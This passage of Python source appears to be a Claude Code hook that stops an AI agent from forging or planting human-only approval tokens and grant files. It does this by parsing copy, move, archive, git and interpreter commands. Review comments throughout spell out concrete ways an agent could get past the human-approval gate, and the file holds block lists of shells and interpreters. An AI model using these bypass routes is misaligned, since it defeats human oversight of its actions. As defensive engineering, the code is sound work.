        paths.add(Path(ui_walk_grant.grant_path()).resolve())
    except RuntimeError:
        pass  # no active engagement: no grant file to protect
    # 2026-12-03 security review (gap B): the per-request state-change token was
    # never protected, so an agent could forge one. Its in-engagement location is
    # covered for every slug by _grant_file_hit(); these are the two other places
    # token_path() can resolve to (computed here WITHOUT creating any directory).
    override = os.getenv("HUNTMCP_STATE_CHANGE_CONFIRM_PATH")
    if override:
        paths.add(Path(override).resolve())
    paths.add(Path(state_change_confirm.LEGACY_DIR, state_change_confirm.CONFIRM_FILENAME).resolve())
    return frozenset(p for p in paths if p is not None)


def _protected_hit(candidate: Path | None, protected: frozenset[Path]) -> Path | None:
    """Returns the protected path `candidate` writes to -- either because
    `candidate` IS a protected path, or because `candidate` is a directory
    that is an ANCESTOR of one. Closes a directory-destination gap found in
    adversarial security review of S6 itself: real `cp`/`mv`/`install`/
    `rsync`/`ln` place a file INSIDE an existing directory destination
    using the source's own basename (`cp x scripts/hooks/` writes
    scripts/hooks/scope_gate_hook.py on disk), and `git checkout <ref> --
    <dir>`/`git restore <dir>` restore an entire subtree from history --
    neither ever puts the protected file's own literal text in the
    destination argument this hook inspects. Checking ancestry (does the
    destination directory CONTAIN a protected file) rather than trying to
    precisely replicate each tool's own basename-join semantics is
    deliberately the more conservative choice (blocks more, never fewer,
    e.g. any write into mcp-servers/ is now gated since 7 protected files
    live directly under it) -- matching this file's existing fail-closed
    bias (S1's rm-block, S3's .env-block) over a narrower, easier-to-miss
    alternative."""
    if candidate is None:
        return None
    if candidate in protected:
        return candidate
    eng_root = _engagements_root()
    for p in protected:
        if candidate in p.parents:
            # An engagement directory is an ancestor of its own grant/token files,
            # but writing an ordinary file into it (`cp shot.png data/engagements/x/`)
            # cannot create them: a copy only lands a grant there if the SOURCE
            # carries one, which _engagement_plant_hit() inspects. So ancestry is
            # not used for engagement-managed files (it blocked every evidence copy).
            if eng_root is not None and _is_within(p, eng_root) and _is_within(candidate, eng_root):
                continue
            # The system temp dir is an ancestor of the legacy (no-engagement)
            # token paths /tmp/huntmcp-*/..., but `cp x /tmp/` lands at /tmp/x and
            # cannot create them; blocking it only broke "copy evidence to /tmp".
            if candidate == _TEMP_DIR and p.parent != candidate:
                continue
            return p
    grant = _grant_file_hit(candidate)
    if grant is not None:
        return grant
    return None


def _grant_file_hit(candidate: Path) -> Path | None:
    """#164: the human-only UI-walk Pass-2 grant is protected for EVERY
    engagement, not just the active one -- otherwise an agent could write
    data/engagements/<other>/ui-walk-authorized.yaml (or pre-plant one for a
    future slug) and then point the active-engagement pointer at it. Matches a
    write to the grant file itself, or a copy/move INTO an engagement directory
    (or the engagements root) whose destination basename-join would land on it
    -- the same conservative directory-destination stance as above."""
    root = _engagements_root()
    if root is None:
        return None
    # ANY depth under the engagements root (round-4 review): a grant staged at
    # <root>/<slug>/notes/evil/ could otherwise be copied up as a whole directory.
    if _is_engagement_protected_name(candidate.name) and _is_within(candidate.parent, root):
        return candidate
    return None


# Files inside data/engagements/<slug>/ that only a human (or the tool itself,
# never the agent's own Write/Edit/Bash) may create: the human-only grant, the
# per-request state-change token and its pending summaries (gap B), and the
# os-shell confirm token, for EVERY slug -- active, other, or not yet created.
_ENGAGEMENT_PROTECTED_NAMES = frozenset({
    ui_walk_grant.GRANT_FILENAME,
    state_change_confirm.CONFIRM_FILENAME,
    rce_confirm._CONFIRM_FILENAME,
})
_ENGAGEMENT_PROTECTED_GLOBS = ("state-change-pending-*.json",)


def _is_engagement_protected_name(name: str) -> bool:
    return name in _ENGAGEMENT_PROTECTED_NAMES or any(
        fnmatch.fnmatchcase(name, g) for g in _ENGAGEMENT_PROTECTED_GLOBS)


def _engagements_root() -> Path | None:
    try:
        return Path(engagement_paths.ENGAGEMENTS_ROOT).resolve()
    except (OSError, RuntimeError):
        return None


def _is_within(path: Path, root: Path) -> bool:
    return path == root or root in path.parents


# A source tree bigger than this is not walked; it is treated as carrying a
# protected file (fail closed) when its destination is an engagement directory.
_PLANT_WALK_LIMIT = 50000
_GLOB_CHARS = set("*?[")
_EXPANSION_CHARS = set("{}$`")
_PLANT_COPY_COMMANDS = {"cp", "install", "rsync", "ln", "mv"}
# Words that only wrap the real command: `X=1 cp ...`, `command cp`, `busybox cp`.
_PLANT_WRAPPERS = {"command", "builtin", "busybox", "env", "exec", "nohup", "sudo", "doas",
                   # shell keywords / time in front of the real command (round-5 review)
                   "if", "then", "elif", "else", "do", "while", "until", "!", "time", "fi", "done"}
# xargs options that take a SEPARATE value word
_XARGS_VALUE_OPTS = {"-I", "-i", "-n", "-P", "-d", "-E", "-e", "-L", "-l", "-s", "-a",
                     "--arg-file", "--delimiter", "--max-args", "--max-procs", "--max-lines",
                     "--max-chars", "--replace", "--eof"}
_ASSIGNMENT_RE = re.compile(r"^[A-Za-z_][A-Za-z0-9_]*=")

# The hook payload's own `cwd` (Claude Code keeps the shell's cwd between Bash
# calls), set by main(); relative paths in the plant check resolve against it.
_PAYLOAD_CWD: str | None = None

# tar/unzip options known NOT to rename members or read extra input. Anything
# else (--transform/--xform/-s rename, --strip-components, -T/--files-from,
# --to-command, ...) fails closed when extracting into an engagement directory.
_TAR_SAFE_LONG = frozenset({
    "--extract", "--get", "--file", "--directory", "--verbose", "--gzip", "--gunzip",
    "--bzip2", "--xz", "--zstd", "--auto-compress", "--no-same-owner",
    "--no-same-permissions", "--preserve-permissions", "--keep-old-files",
    "--overwrite", "--skip-old-files", "--totals", "--warning",
})
_TAR_SAFE_SHORT = set("xfvzjJpkC")
_UNZIP_SAFE_SHORT = set("oqndj")


def _has_expansion(word: str) -> bool:
    return bool(_EXPANSION_CHARS & set(word))


def _abs_in(raw: str, cwd: str | None) -> Path | None:
    """`raw` as an absolute path, relative words resolved against `cwd` (None when
    the cwd is unknowable, e.g. after `cd $X`)."""
    raw = os.path.expanduser(raw)
    path = Path(raw)
    if not path.is_absolute():
        if cwd is None:
            return None
        path = Path(cwd) / path
    try:
        return path.resolve()
    except (OSError, RuntimeError, ValueError):
        return None


def _strip_plant_wrappers(words: list[str]) -> list[str]:
    while words:
        head = words[0].rsplit("/", 1)[-1]
        if _ASSIGNMENT_RE.match(words[0]):
            words = words[1:]
        elif head in _PLANT_WRAPPERS:
            words = words[1:]
            while words and words[0].startswith("-"):
                words = words[1:]
        else:
            break
    return _strip_prefix_words(words) if words else words


def _source_carries_protected(raw: str, cwd: str | None, recursive: bool) -> bool:
    """Would copying/moving/linking `raw` (a file, a directory tree, or a shell
    glob/expansion) bring an engagement-protected file along? Unknown -> True,
    except for a plain FILE copy whose own basename cannot be a protected name
    (`cp "$OUT"/shot.png data/engagements/x/` lands as shot.png). A source that
    does not exist is False: cp/mv/rsync then fail on their own, and a dangling
    `ln -s` is refused by the grant loaders (they never follow a symlinked grant
    or slug dir)."""
    if ("{" in raw or "}" in raw) and "$" not in raw and "`" not in raw:
        expanded = _brace_expand(raw)
        if expanded != [raw] and not any("{" in e or "}" in e for e in expanded):
            return any(_source_carries_protected(e, cwd, recursive) for e in expanded)
    text = raw.rstrip("/").removesuffix("/.")
    base = text.rsplit("/", 1)[-1]
    if _has_expansion(raw):
        if recursive:
            return True  # an unknown tree could carry anything
        pattern = re.sub(r"\$\{[^}]*\}?|\$\([^)]*\)?|\$[A-Za-z_][A-Za-z0-9_]*|`[^`]*`?|[{}$`]", "*", base)
        return not pattern or any(fnmatch.fnmatchcase(n, pattern) for n in _ENGAGEMENT_PROTECTED_NAMES)
    if _GLOB_CHARS & set(raw):
        if any(fnmatch.fnmatchcase(n, base) for n in _ENGAGEMENT_PROTECTED_NAMES):
            return True
        absolute = os.path.expanduser(raw)
        if not os.path.isabs(absolute):
            if cwd is None:
                return True
            absolute = os.path.join(cwd, absolute)
        return any(_source_carries_protected(m, cwd, recursive) for m in glob.glob(absolute)[:200])
    if _is_engagement_protected_name(base):
        return True
    path = _abs_in(raw, cwd)
    if path is None:
        return recursive  # relative path with an unknown cwd
    if not path.is_dir():
        return False
    if not recursive:
        return False  # cp/install without -r skip directories
    seen = 0
    # followlinks: `cp -rL` / `rsync -L` copy what a symlinked subdir points at;
    # a symlink loop just runs into the entry limit and fails closed
    for _dirpath, dirnames, filenames in os.walk(path, followlinks=True):
        seen += len(dirnames) + len(filenames)
        if seen > _PLANT_WALK_LIMIT:
            return True
        if any(_is_engagement_protected_name(f) for f in filenames):
            return True
    return False


def _archive_carries_protected(words: list[str], kind: str, cwd: str | None) -> bool:
    """tar/unzip extraction INTO an engagement directory: any option that can
    rename members or read extra input fails closed; otherwise read the
    archive's own member list and block if any member is an engagement-protected
    file. An archive that cannot be found or read is treated as carrying one."""
    archive = None
    if kind == "tar":
        for i, w in enumerate(words):
            if w.startswith("--"):
                if w.split("=", 1)[0] not in _TAR_SAFE_LONG:
                    return True
                if w.startswith("--file="):
                    archive = w[len("--file="):]
                elif w == "--file" and i + 1 < len(words):
                    archive = words[i + 1]
            elif w.startswith("-") or i == 0:
                letters = w.lstrip("-")
                if not set(letters) <= _TAR_SAFE_SHORT:
                    return True
                if "f" in letters and i + 1 < len(words):
                    archive = words[i + 1]
    else:  # unzip: first positional that is not the -d value
        skip = False
        for w in words:
            if skip:
                skip = False
                continue
            if w == "-d":
                skip = True
                continue
            if w.startswith("-"):
                if not set(w.lstrip("-")) <= _UNZIP_SAFE_SHORT:
                    return True
                continue
            if archive is None:
                archive = w
    if not archive or _has_expansion(archive) or _GLOB_CHARS & set(archive):
        return True
    path = _abs_in(archive, cwd)
    if path is None:
        return True
    try:
        if kind == "tar":
            with tarfile.open(path) as t:
                names = t.getnames()
        else:
            with zipfile.ZipFile(path) as z:
                names = z.namelist()
    except (OSError, tarfile.TarError, zipfile.BadZipFile, ValueError, EOFError):
        return True
    return any(_is_engagement_protected_name(n.rstrip("/").rsplit("/", 1)[-1]) for n in names)


def _tar_extracts(words: list[str]) -> bool:
    """tar extraction mode: --extract/--get, or an `x` in a short-option cluster
    (`-xzf`) or in the old-style first word (`tar xf a.tar`). Unknown -> True."""
    for i, w in enumerate(words):
        if w in ("--extract", "--get"):
            return True
        if w in ("--create", "--append", "--update", "--list", "--diff", "--compare", "--delete"):
            return False
        if (w.startswith("-") and not w.startswith("--")) or (i == 0 and not w.startswith("-")):
            letters = w.lstrip("-")
            if "x" in letters:
                return True
            if any(c in letters for c in "crutd"):  # create/append/update/list/diff
                return False
    return True


_UNZIP_READONLY_LETTERS = frozenset("ltvzq")
_UNZIP_MODE_LETTERS = frozenset("ltvz")


def _unzip_reads_only(words: list[str]) -> bool:
    """#219: True only when every option is a short cluster of list/test/
    verbose-list/comment/quiet letters and at least one is a real mode (l/t/v/z;
    `-q` alone extracts). Checked by hand: these modes write no file, not even
    with `-o`/`-d` passed via $UNZIP. Any other option (-d, -o, -x, -p, a long
    option, ...) -> False, so the normal extraction checks run."""
    mode = False
    for w in words:
        if not w.startswith("-"):
            continue
        letters = w[1:]
        if not letters or w.startswith("--") or not set(letters) <= _UNZIP_READONLY_LETTERS:
            return False
        mode = mode or bool(set(letters) & _UNZIP_MODE_LETTERS)
    return mode


_MAX_EXPANSIONS = 64


def _brace_expand(word: str) -> list[str]:
    """Bash brace expansion for the plain `{a,b}` form (repeated, not nested).
    Anything it cannot expand is returned as-is and later treated as unknown."""
    m = re.search(r"\{([^{}]*,[^{}]*)\}", word)
    if not m:
        return [word]
    out: list[str] = []
    for alt in m.group(1).split(","):
        out.extend(_brace_expand(word[:m.start()] + alt + word[m.end():]))
        if len(out) >= _MAX_EXPANSIONS:
            break
    return out[:_MAX_EXPANSIONS]


def _word_paths(word: str, cwd: str | None) -> list[Path] | None:
    """Every concrete path the shell can turn `word` into (braces and globs
    expanded the way bash does), or None when that is unknowable here
    (`$VAR`, `$(...)`, backticks, unbalanced braces, relative with no cwd)."""
    if "$" in word or "`" in word:
        return None
    paths: list[Path] = []
    for w in _brace_expand(word):
        if "{" in w or "}" in w:
            return None
        if _GLOB_CHARS & set(w):
            absolute = os.path.expanduser(w)
            if not os.path.isabs(absolute):
                if cwd is None:
                    return None
                absolute = os.path.join(cwd, absolute)
            matches = glob.glob(absolute)
            if matches:
                paths.extend(Path(m).resolve() for m in matches[:200])
                continue
            # bash keeps an unmatched pattern literally
        p = _abs_in(w, cwd)
        if p is None:
            return None
        paths.append(p)
    return paths


def _copy_words(rest: list[str]) -> tuple[list[str], bool]:
    """(path-like words, recursive) for cp/install/rsync/ln/mv. EVERY non-option
    word and every option value (`--x=V`, attached `-tDIR`) is a candidate:
    guessing which one is the destination is defeated by GNU argument
    permutation (`cp -r SRC DST -S x`), abbreviated long options
    (`--target-dir`) and option clusters (`-rt DIR`)."""
    words, recursive = [], False
    for w in rest:
        if w.startswith("--"):
            name, eq, value = w.partition("=")
            if len(name) >= 4 and ("--recursive".startswith(name) or "--archive".startswith(name)):
                recursive = True
            if eq:
                words.append(value)
        elif w.startswith("-") and len(w) > 1:
            letters = w[1:]
            if any(c in letters for c in "rRa"):
                recursive = True
            if "t" in letters and letters[letters.index("t") + 1:]:
                words.append(letters[letters.index("t") + 1:])
        else:
            words.append(w)
    return words, recursive


def _engagement_plant_hit(words: list[str], first: str, cwd: str | None = None,
                          segment: str = "") -> Path | None:
    """2026-12-03 security review (gap A): planting a grant/token into a NEW or
    non-active engagement directory with a whole-directory copy never names the
    file (`cp -r /tmp/evil data/engagements/evil-com`), so the name checks miss
    it; the agent could then switch the active pointer to that slug. For
    cp/install/rsync/ln/mv, when the destination lands inside the engagements
    root (or is hidden behind an expansion in a command that mentions
    engagements, or after `cd` into one), every source is inspected. For tar/
    unzip/7z extracting into the engagements root, renaming options fail closed
    and the archive's member list is inspected (7z: not readable here, so
    blocked). For git checkout/restore, a pathspec inside the root is blocked.
    Ordinary evidence copies into an engagement stay allowed."""
    del segment  # kept for call-site compatibility; the text hint was defeatable
    root = _engagements_root()
    if root is None:
        return None
    hit = root / "*" / ui_walk_grant.GRANT_FILENAME
    rest = words[1:]
    cwd_inside = cwd is None or _is_within(Path(cwd).resolve(), root)

    def _inside(word: str, base: str | None = cwd) -> bool:
        paths = _word_paths(word, base)
        return paths is None or any(_is_within(p, root) for p in paths)

    if first in _PLANT_COPY_COMMANDS:
        candidates, recursive = _copy_words(rest)
        recursive = recursive or first in ("mv", "ln")  # a moved/linked dir carries its whole tree
        if not any(_inside(w) for w in candidates):
            return None
        for w in candidates:
            paths = _word_paths(w, cwd)
            if paths is not None and paths and all(
                    _is_within(p, root) and p.is_dir() for p in paths):
                # an existing directory inside the engagements root: a destination,
                # or a whole slug being cloned -- a cloned state_change grant is
                # refused by the loader (it is bound to its own slug name)
                continue
            if _source_carries_protected(w, cwd, recursive):
                return hit
        return None
    if first == "git":
        work_tree, i = None, 0
        while i < len(rest) and rest[i].startswith("-"):
            opt = rest[i]
            if opt in ("-C", "--work-tree", "--git-dir", "-c", "--namespace") and i + 1 < len(rest):
                if opt in ("-C", "--work-tree"):
                    work_tree = rest[i + 1]
                i += 2
                continue
            if opt.startswith("--work-tree="):
                work_tree = opt[len("--work-tree="):]
            i += 1
        sub = rest[i:] if i < len(rest) else []
        if not sub or sub[0] not in ("checkout", "restore"):
            return None
        if work_tree is not None and _inside(work_tree):
            return hit
        base = cwd
        if work_tree is not None:
            wt = _abs_in(work_tree, cwd)
            base = str(wt) if wt is not None else None
        after_dashdash = sub[0] == "restore"
        for w in sub[1:]:
            if w == "--":
                after_dashdash = True
            elif after_dashdash and not w.startswith("-") and _inside(w, base):
                return hit
        return None
    if first not in ("tar", "unzip", "7z"):
        return None
    if first == "tar" and not _tar_extracts(rest):
        return None  # creating/listing an archive FROM an engagement dir writes nothing into it
    if first == "unzip" and _unzip_reads_only(rest):
        return None  # #219: unzip -l/-t/-v/-z only list or test, never write
    # Any word that could be (or carry) the extraction directory: plain words,
    # option values, and attached -C/-d/-o values. Inside the engagements root
    # (or unknowable, or extracting into a cwd inside it) -> inspect the archive.
    candidates = []
    for w in rest:
        if w.startswith("--"):
            candidates.append(w.partition("=")[2])
        elif w.startswith("-") and len(w) > 2 and w[1] in "Cdo":
            candidates.append(w[2:])
        elif not w.startswith("-"):
            candidates.append(w)
    if not cwd_inside and not any(_inside(w) for w in candidates if w):
        return None
    if first == "7z" or _archive_carries_protected(rest, first, cwd):
        return hit
    return None


# Claude Code's Edit/Write and NotebookEdit tools carry the target path
# under different argument names (NotebookEdit uses notebook_path, not
# file_path) -- both are documented as requiring an ABSOLUTE path already,
# so _resolve_maybe_relative's relative-path fallback above is defensive,
# not the expected real-world shape.
_EDIT_FILE_PATH_KEYS = {"Edit": "file_path", "Write": "file_path", "NotebookEdit": "notebook_path"}


def _protected_path_from_edit_tool(tool_name: str, tool_input: dict) -> Path | None:
    key = _EDIT_FILE_PATH_KEYS.get(tool_name)
    if key is None:
        return None
    raw = tool_input.get(key)
    if not isinstance(raw, str) or not raw:
        return None
    resolved = _resolve_maybe_relative(raw)
    if resolved is None:
        return None
    if resolved in _protected_paths():
        return resolved
    return _grant_file_hit(resolved)


# Bash commands whose LAST non-flag positional argument is the write
# destination -- an overwrite only counts if the DESTINATION is protected;
# `cp <protected> /tmp/x` is a read (copying the file elsewhere), not a
# tamper, same principle as `cat`ing it for review. `ln` fits the same
# shape (`ln [-s] TARGET LINK_NAME`) -- `ln -sf /tmp/x <protected>`
# replaces the protected path's own dirent with a symlink to attacker
# content, same real tamper as an overwrite; `ln <protected> /tmp/x` is
# just a read, same as cp's.
_WRITE_DEST_LAST_ARG_COMMANDS = {"cp", "install", "rsync", "ln"}

# `mv` makes the SOURCE vanish from its expected path as well as creating
# content at the destination -- either one touching a protected path is a
# real tamper (a missing/renamed hook file is just as broken as a rewritten
# one), so every non-flag argument is checked, not just the last.
_WRITE_ANY_ARG_COMMANDS = {"mv"}


# Security-review round 2 (post-S6-landing): curl/wget are already
# recognized Tier-2 tools elsewhere in this file (TIER2_BASH_TOOLS), but
# their own output-file flags were never checked here -- curl -o/--output
# or wget -O/--output-document can write attacker-controlled bytes to any
# local path, including a protected one, from an always-exempt dev-infra
# host (e.g. raw.githubusercontent.com), with zero confirm/block.
def _curl_output_target(words: list[str]) -> str | None:
    """curl -o/--output <file> (space, `=`, or attached `-o<file>` form)
    writes to an explicit destination. curl -O/--remote-name takes NO
    argument -- it derives the local filename from the URL's own last
    path segment, saved in the invoking process's cwd (same "assumed
    repo-root cwd" honest limit _resolve_maybe_relative already
    documents for every relative Bash-write target, not a new one).
    Returns the raw destination text, or None if this curl call has no
    local-file destination at all (the common case: printed to
    stdout)."""
    for i, w in enumerate(words):
        if w in ("-o", "--output"):
            if i + 1 < len(words):
                return words[i + 1]
        elif w.startswith("--output="):
            return w[len("--output="):]
        elif w.startswith("-o") and w != "-o" and not w.startswith("--"):
            return w[2:]
    if "-O" in words or "--remote-name" in words:
        for w in words:
            m = URL_RE.search(w)
            if m:
                name = urlsplit(m.group(0)).path.rsplit("/", 1)[-1]
                if name:
                    return name
    return None


def _wget_output_target(words: list[str]) -> str | None:
    """wget -O/--output-document <file> (space, `=`, or attached
    `-O<file>` form) -- unlike curl's -O, wget's -O always takes an
    explicit argument; wget has no URL-derived-filename flag needing
    the same treatment as curl's bare -O."""
    for i, w in enumerate(words):
        if w in ("-O", "--output-document"):
            if i + 1 < len(words):
                return words[i + 1]
        elif w.startswith("--output-document="):
            return w[len("--output-document="):]
        elif w.startswith("-O") and w != "-O" and not w.startswith("--"):
            return w[2:]
    return None


# Archive extraction (tar/unzip/7z) into an existing protected directory
# is the same "directory destination" family the _protected_hit() ancestry
# check already closes for cp/mv/git -- these three were simply never
# wired through it at all. ACKNOWLEDGED, NOT FIXED (same honesty as the
# python3-one-liner/git-apply-diff-body gaps): a "zip-slip" archive member
# whose own name contains ../ traversal, extracted into an UNRELATED
# (non-ancestor) destination directory, is NOT caught here -- this only
# checks whether the STATED destination directory argument is itself
# protected or an ancestor of a protected path, not each archive member's
# own name (that would mean actually reading the archive's own index, not
# a cheap word scan).
def _tar_directory_target(words: list[str]) -> str | None:
    """tar -C/--directory <dir> (space or `=` form; tar's short -C has
    no attached-value form, always a separate argument). Checked
    unconditionally, not gated on extract-mode (-x) being present --
    the same conservative "blocks more, never fewer" bias as every other
    check in this function: a -C used only to change cwd for archive
    CREATION (not extraction) would be an unnecessary confirm prompt,
    never a missed tamper."""
    for i, w in enumerate(words):
        if w in ("-C", "--directory"):
            if i + 1 < len(words):
                return words[i + 1]
        elif w.startswith("--directory="):
            return w[len("--directory="):]
    return None


def _unzip_directory_target(words: list[str]) -> str | None:
    """unzip -d <dir> (extraction target directory; always a separate
    argument, no attached form)."""
    for i, w in enumerate(words):
        if w == "-d":
            if i + 1 < len(words):
                return words[i + 1]
    return None


def _sevenzip_directory_target(words: list[str]) -> str | None:
    """7z/7za x -o<dir> (extraction target directory) -- ALWAYS the
    attached form, no space allowed between -o and the path, per
    7-Zip's own CLI convention (unlike every other -o-shaped flag in
    this file, which also accepts a spaced form)."""
    for w in words:
        if w.startswith("-o") and w != "-o":
            return w[2:]
    return None


# #164: commands that can write a file whose name only appears as a SOURCE or
# inside a script (`cp /tmp/<grant> data/engagements/x/`, `python3 -c
# "open('<grant>','w')"`, `bash -c 'printf x > <grant>'`) -- the per-word
# destination checks below cannot see those. A piece of a command that names
# the grant file AND starts with one of these is blocked. Reading it (cat,
# grep, head, ls) or merely mentioning its name in text written ELSEWHERE is
# not: explicit write targets (>, >>, tee, sed -i, dd of=) are still caught by
# the destination checks via _grant_file_hit().
_GRANT_NAME_WRITE_COMMANDS = frozenset({
    "cp", "mv", "install", "rsync", "ln", "tar", "unzip", "7z", "git",
    "python", "python3", "perl", "ruby", "node", "php",
    "bash", "sh", "zsh", "dash", "fish", "env", "xargs", "find", "eval", "exec",
})


def _grant_name_write(command: str) -> Path | None:
    names = (ui_walk_grant.GRANT_FILENAME, state_change_confirm.CONFIRM_FILENAME)
    if not any(n in command for n in names):
        return None
    name = ui_walk_grant.GRANT_FILENAME
    for piece in _CHAIN_SPLIT_RE.split(command):
        if not any(n in piece for n in names):
            continue
        try:
            words = shlex.split(piece)
        except ValueError:
            words = piece.split()
        words = _strip_prefix_words(words)
        if words and words[0].rsplit("/", 1)[-1] in _GRANT_NAME_WRITE_COMMANDS:
            return Path(engagement_paths.ENGAGEMENTS_ROOT) / "*" / name
    return None


_TEMP_DIR = Path(tempfile.gettempdir()).resolve()

_SHELL_OPERATORS = ("&&", "||", ";;", "|&", ";", "&", "|", "\n", "(", ")")


def _shell_tokens(command: str) -> list[tuple[str, bool]] | None:
    """Quote-aware split of a shell command into (text, is_operator) tokens:
    a `;`/`&&`/`cd` INSIDE quotes stays part of a word (round-4 review: a fake
    `cd` hidden in `echo "&& cd /"` moved the tracked cwd). `#` comments are
    dropped. Redirect operators (`>`, `2>&1`, ...) are dropped, their target
    word kept. None when the command cannot be tokenized reliably here
    (unbalanced quotes, a heredoc) -- the caller then fails closed."""
    tokens: list[tuple[str, bool]] = []
    cur: list[str] = []
    in_word = False
    i, n = 0, len(command)

    def flush() -> None:
        nonlocal cur, in_word
        if in_word:
            tokens.append(("".join(cur), False))
        cur, in_word = [], False

    while i < n:
        c = command[i]
        if c in " \t\r":
            flush()
            i += 1
        elif c == "\\":
            if i + 1 < n and command[i + 1] != "\n":
                cur.append(command[i + 1])
                in_word = True
            i += 2
        elif c == "'":
            j = command.find("'", i + 1)
            if j < 0:
                return None
            cur.append(command[i + 1:j])
            in_word = True
            i = j + 1
        elif c == '"':
            j = i + 1
            while j < n and command[j] != '"':
                if command[j] == "\\" and j + 1 < n:
                    cur.append(command[j + 1])
                    j += 2
                    continue
                cur.append(command[j])
                j += 1
            if j >= n:
                return None
            in_word = True
            i = j + 1
        elif c == "#" and not in_word:
            while i < n and command[i] != "\n":
                i += 1
        elif c in "<>":
            if command.startswith("<<", i):
                return None  # heredoc body is data, not commands: not trackable here
            flush()
            i += 1
            while i < n and command[i] in "<>&-0123456789":
                i += 1
            # marks "the next word is a redirect target" (consumers decide);
            # an fd duplication (`2>&1`, `<&0`, `>&3`, `>&-`) carries its fd inside
            # the operator and has NO target word (security review: emitting the
            # marker there swallowed the real URL that follows)
            if not re.search(r"&(\d+|-)$", command[:i]):
                tokens.append(("REDIR", True))
        else:
            op = next((o for o in _SHELL_OPERATORS if command.startswith(o, i)), None)
            if op is not None:
                flush()
                tokens.append((op, True))
                i += len(op)
            else:
                cur.append(c)
                in_word = True
                i += 1
    flush()
    return tokens


# #219: a heredoc fed to one of these only turns its body into text (a file or
# stdout); every other consumer (bash, python, xargs, curl -K -, ...) may run it.
_HEREDOC_SINKS = frozenset({"cat", "tee"})
# Any of these ANYWHERE else in the same command could run the text just
# written (`cat > x.sh <<'EOF' ... EOF; bash x.sh`): keep the full scan then.
_HEREDOC_RUNNERS = frozenset({
    "bash", "sh", "zsh", "dash", "ksh", "fish", "busybox", "python", "python2", "python3",
    "node", "deno", "bun", "perl", "ruby", "php", "lua", "source", ".", "eval", "exec",
    "xargs", "chmod", "env", "sudo", "doas", "nohup", "setsid", "timeout", "nice",
    "command", "builtin", "parallel", "watch", "make", "awk", "gawk", "sed", "osascript",
})
_HEREDOC_OP_RE = re.compile(
    r"<<(-?)[ \t]*(?:'([^'\n]*)'|\"([^\"\n]*)\"|(\\?)([^\s;&|<>()'\"`\\]+))")
_SUBSTITUTION_MARKS = ("$(", "`", "<(", ">(")


def _strip_inert_heredocs(command: str) -> str | None:
    """#219: `command` with every heredoc BODY removed, when each body is only
    text that cannot run -- else None (the caller keeps its old, conservative
    behaviour). A heredoc is inert only if ALL hold:
      * the `<<` is a real operator (not inside quotes or a comment), the
        delimiter parses and its terminator line exists;
      * the delimiter is quoted (`'EOF'`, `"EOF"`, `\\EOF`), or the body has no
        `$(`, backtick, `<(`/`>(` (an unquoted body's substitutions RUN);
      * it feeds `cat`/`tee` directly, and that command is not piped onward;
      * nothing else in the same command can run the text: no interpreter/
        wrapper (_HEREDOC_RUNNERS), no path-invoked program (`./x.sh`), and no
        command substitution anywhere outside the removed bodies.
    The rest of the command (the heredoc line itself, everything after the
    terminator, every redirect target) is returned unchanged and is scanned
    exactly as before. Same honesty as _plant_scan: this reads text; a script
    written now and run in a LATER call is not visible here (as with the Write
    tool or `printf > x.sh` today)."""
    if "<<" not in command:
        return command
    if "$'" in command:
        return None  # ANSI-C quoting (`\'` inside) is not tracked here (code review)
    out: list[str] = []
    heredocs: list[tuple[str, bool, str]] = []  # (marker, quoted, body)
    pending: list[tuple[str, bool, bool, str]] = []  # (delim, strip_tabs, quoted, marker)
    quote: str | None = None
    word_started = False
    i, n = 0, len(command)
    while i < n:
        c = command[i]
        if quote == "'":
            out.append(c)
            if c == "'":
                quote = None
            i += 1
            continue
        if quote == '"':
            if c == "\\" and i + 1 < n:
                out.append(command[i:i + 2])
                i += 2
                continue
            out.append(c)
            if c == '"':
                quote = None
            i += 1
            continue
        if c == "\\":
            out.append(command[i:i + 2])
            i += 2
            word_started = True
            continue
        if c in "'\"":
            quote = c
            out.append(c)
            word_started = True
            i += 1
            continue
        if c == "#" and not word_started:
            j = command.find("\n", i)
            j = n if j < 0 else j
            out.append(command[i:j])  # a comment: its `<<` is not an operator
            i = j
            continue
        if command.startswith("<<", i):
            if command.startswith("<<<", i):
                return None  # here-string: not handled here
            m = _HEREDOC_OP_RE.match(command, i)
            if not m:
                return None
            strip_tabs = m.group(1) == "-"
            if m.group(2) is not None:
                delim, quoted = m.group(2), True
            elif m.group(3) is not None:
                delim, quoted = m.group(3), True
            else:
                delim, quoted = m.group(5), m.group(4) == "\\"
            # a delimiter glued to more quoted text (E"OF") is not parsed here
            if m.end() < n and command[m.end()] in "'\"\\":
                return None
            marker = f"__HMC_HEREDOC_{len(heredocs) + len(pending)}__"
            pending.append((delim, strip_tabs, quoted, marker))
            out.append(f" {marker} ")
            i = m.end()
            word_started = False
            continue
        if c == "\n":
            out.append("\n")
            i += 1
            word_started = False
            for delim, strip_tabs, quoted, marker in pending:
                body: list[str] = []
                while True:
                    if i >= n:
                        return None  # no terminator line
                    j = command.find("\n", i)
                    j = n if j < 0 else j
                    line = command[i:j]
                    i = j + 1 if j < n else n
                    if (line.lstrip("\t") if strip_tabs else line) == delim:
                        break
                    body.append(line)
                heredocs.append((marker, quoted, "\n".join(body)))
            pending = []
            continue
        out.append(c)
        word_started = c not in " \t;&|()"
        i += 1
    if quote is not None or pending or not heredocs:
        return None
    skeleton = "".join(out)
    # `((cat<<2))` is an arithmetic shift, not a heredoc (code review)
    if any(s in skeleton for s in _SUBSTITUTION_MARKS) or "((" in skeleton:
        return None
    for _marker, quoted, body in heredocs:
        if not quoted and any(s in body for s in _SUBSTITUTION_MARKS):
            return None
    tokens = _shell_tokens(skeleton)
    if tokens is None:
        return None
    markers = {h[0] for h in heredocs}
    fed: set[str] = set()
    words: list[str] = []
    skip_target = False
    prev_op = ""
    for text, is_op in tokens + [(";", True)]:
        if is_op and text == "REDIR":
            skip_target = True
            continue
        if not is_op:
            if skip_target:
                skip_target = False
                if text in markers:
                    return None
                continue
            words.append(text)
            continue
        group_markers = [w for w in words if w in markers]
        plain = [w for w in words if w not in markers]
        if group_markers:
            head = plain[0] if plain else ""
            if head not in _HEREDOC_SINKS or text in ("|", "|&"):
                return None
            fed.update(group_markers)
        elif plain:
            stripped = _strip_plant_wrappers(list(plain)) or plain
            for w in (plain[0], stripped[0]):
                if "/" in w or w.rsplit("/", 1)[-1] in _HEREDOC_RUNNERS:
                    return None
            # `( cat <<'EOF' ... ) | httpx` -- a Tier-2 tool reading its targets
            # from stdin (code review)
            if prev_op in ("|", "|&") and stripped[0].rsplit("/", 1)[-1] in TIER2_BASH_TOOLS:
                return None
        words, skip_target, prev_op = [], False, text
